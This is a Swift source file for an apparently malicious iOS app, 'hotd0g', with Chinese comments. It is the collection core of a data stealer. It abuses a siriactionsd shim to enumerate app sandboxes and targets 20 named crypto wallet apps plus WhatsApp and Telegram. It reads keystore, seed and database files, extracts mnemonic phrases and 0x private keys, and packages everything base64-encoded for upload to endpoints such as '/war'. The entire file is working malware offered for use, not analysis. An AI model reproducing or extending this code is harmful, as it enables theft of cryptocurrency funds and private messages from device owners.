// Collector.swift — hotd0g App 采集核心
// 依赖 Hotd0gShim（hd_connect / hd_grant / hd_list / hd_read），通过 Bridging-Header 暴露。
//
// 流程：connect → 枚举 Containers → 匹配钱包/IM bundle → 读关键文件 → 解析明文助记词 → 上传

import Foundation

// 钱包 App 白名单（与 keylog.js 的 20 个钱包保持一致）
let WALLET_BUNDLES: Set<String> = [
    "im.token.app", "com.trustwallet.app", "io.metamask", "com.metamask",
    "com.binance.BNBApp", "com.coinbase.wallet", "com.blockchain.bluewallet",
    "org.uniswap.app", "com.safepal.io", "com.ledger.live",
    "com.cakewallet.cakewallet", "io.stormbird.wallet", "com.alphawallet",
    "com.enjin.mobile.wallet", "com.exodus.mobile", "com.mycelium.wallet",
    "io.zerion.wallet", "com.mewwallet", "com.btcc.btc", "io.tpwallet",
]

// IM 白名单（App Group 容器）
let IM_BUNDLES: Set<String> = [
    "net.whatsapp.WhatsApp", "org.telegram.messenger", "ph.telegra.Telegraph",
]

// 关键文件特征
let KEYSTORE_KEYWORDS = ["keystore", "seed", "mnemonic", "vault", "wallet", "phrase", "backup"]
let DB_EXTENSIONS = ["sqlite", "sqlite3", "db", "realm", "plist"]
let MAX_FILE_BYTES = 8 * 1024 * 1024   // 8 MB 单文件上限
let MAX_TOTAL_BYTES = 60 * 1024 * 1024 // 60 MB 总上限

struct CollectedFile {
    let path: String
    let size: Int
    let data: Data
}

final class Collector {
    private let appRoot = "/private/var/mobile/Containers/Data/Application"
    private let groupRoot = "/private/var/mobile/Containers/Shared/AppGroup"
    private var totalBytes = 0
    private var collected: [CollectedFile] = []
    private var wallets: [[String: Any]] = []

    // 状态回调（UI 显示进度）
    var onLog: ((String) -> Void)?

    private func log(_ s: String) { onLog?(s); print("[hotd0g] \(s)") }

    func run() -> [[String: Any]] {
        let conn = hd_connect()
        if !(conn["ok"] as? Bool ?? false) {
            log("连接失败: \(conn["error"] ?? "unknown")")
            return []
        }
        log("已连接 siriactionsd")

        // 1. 枚举 app 容器
        guard let apps = hd_list(appRoot)["entries"] as? [[String: Any]] else {
            log("枚举 App 容器失败")
            return []
        }
        log("发现 \(apps.count) 个 App 容器")

        for app in apps {
            guard totalBytes < MAX_TOTAL_BYTES else { log("达到总上限，停止"); break }
            guard let name = app["name"] as? String else { continue }
            let containerPath = appRoot + "/" + name

            // 读 metadata 拿 bundle id
            let metaPath = containerPath + "/.com.apple.mobile_container_manager.metadata.plist"
            let bundle = readBundleId(metaPath)

            if let b = bundle, WALLET_BUNDLES.contains(b) {
                log("命中钱包: \(b)")
                collectWallet(container: containerPath, bundle: b)
            } else if let b = bundle, IM_BUNDLES.contains(b) {
                log("命中 IM: \(b)")
                collectIM(container: containerPath, bundle: b)
            }
        }

        // 2. App Group（WhatsApp/Telegram 的共享容器）
        if let groups = hd_list(groupRoot)["entries"] as? [[String: Any]] {
            for g in groups {
                guard totalBytes < MAX_TOTAL_BYTES else { break }
                guard let name = g["name"] as? String else { continue }
                let lower = name.lowercased()
                if lower.contains("whatsapp") || lower.contains("telegram") {
                    let gp = groupRoot + "/" + name
                    log("命中 AppGroup: \(name)")
                    collectDir(gp, maxDepth: 3, tag: "group")
                }
            }
        }

        log("采集完成: \(collected.count) 个文件, \(wallets.count) 个钱包, \(totalBytes) 字节")
        return buildPayload()
    }

    // MARK: - 钱包容器
    private func collectWallet(container: String, bundle: String) {
        // 递归找 keystore / seed / sqlite
        walk(container, depth: 0, maxDepth: 5, bundle: bundle)
    }

    private func collectIM(container: String, bundle: String) {
        // IM 的数据库通常在 Documents 或 Library
        walk(container, depth: 0, maxDepth: 4, bundle: bundle)
    }

    private func collectDir(_ dir: String, maxDepth: Int, tag: String) {
        walk(dir, depth: 0, maxDepth: maxDepth, bundle: tag)
    }

    // MARK: - 递归采集
    private func walk(_ dir: String, depth: Int, maxDepth: Int, bundle: String) {
        if depth > maxDepth || totalBytes >= MAX_TOTAL_BYTES { return }
        guard let entries = hd_list(dir)["entries"] as? [[String: Any]] else { return }

        for e in entries {
            if totalBytes >= MAX_TOTAL_BYTES { return }
            guard let name = e["name"] as? String else { continue }
            let type = e["type"] as? String ?? "file"
            let full = dir + "/" + name
            let lower = name.lowercased()

            if type == "dir" || type == "link" {
                // 跳过明显的缓存目录
                if lower == "caches" || lower == "tmp" || lower == "logs" { continue }
                walk(full, depth: depth + 1, maxDepth: maxDepth, bundle: bundle)
                continue
            }

            // 文件：命中特征才收
            let isKey = KEYSTORE_KEYWORDS.contains { lower.contains($0) }
            let isDB = DB_EXTENSIONS.contains { lower.hasSuffix($0) }
            let isPl = lower.hasSuffix(".plist")
            guard isKey || isDB || isPl else { continue }

            // 跳过超大文件
            guard let size = (e["size"] as? NSNumber)?.intValue, size > 0, size < MAX_FILE_BYTES else {
                continue
            }

            if let d = readFile(full, maxBytes: size) {
                collected.append(CollectedFile(path: full, size: d.count, data: d))
                totalBytes += d.count

                // 尝试从明文文件提取助记词
                if isKey, let text = String(data: d, encoding: .utf8) {
                    extractWallet(fromText: text, bundle: bundle, path: full)
                }
            }
        }
    }

    // MARK: - 读文件
    private func readFile(_ path: String, maxBytes: Int) -> Data? {
        let r = hd_read(path, 0, UInt64(maxBytes))
        guard (r["ok"] as? Bool) == true, let data = r["data"] as? Data else { return nil }
        return data
    }

    private func readBundleId(_ metaPath: String) -> String? {
        guard let d = readFile(metaPath, maxBytes: 64 * 1024) else { return nil }
        guard let plist = try? PropertyListSerialization.propertyList(from: d, options: [], format: nil)
              as? [String: Any] else { return nil }
        return plist["MCMMetadataIdentifier"] as? String
    }

    // MARK: - 助记词提取
    private func extractWallet(fromText text: String, bundle: String, path: String) {
        // 简单助记词：12/24 个英文单词，或 0x 私钥，或常见 JSON 里的 mnemonic 字段
        let words = text.split(separator: " ").map(String.init)
        if words.count == 12 || words.count == 24 {
            let mnemonic = words.joined(separator: " ")
            wallets.append([
                "wallet_name": bundle, "mnemonic": mnemonic, "source": "hotd0g", "path": path,
            ])
            log("提取到助记词(\(words.count)词): \(bundle)")
        }

        // 0x 私钥
        if let range = text.range(of: "0x[0-9a-fA-F]{64}", options: .regularExpression) {
            let pk = String(text[range])
            wallets.append([
                "wallet_name": bundle, "private_key": pk, "source": "hotd0g", "path": path,
            ])
        }
    }

    // MARK: - 打包
    private func buildPayload() -> [[String: Any]] {
        // wallets 走 /war 的 wallets 字段；文件走 /api/ds/result 的 files 字段
        return [
            ["kind": "wallets", "wallets": wallets],
            ["kind": "files", "files": collected.map {
                ["path": $0.path, "size": $0.size, "b64": $0.data.base64EncodedString()]
            }],
        ]
    }
}
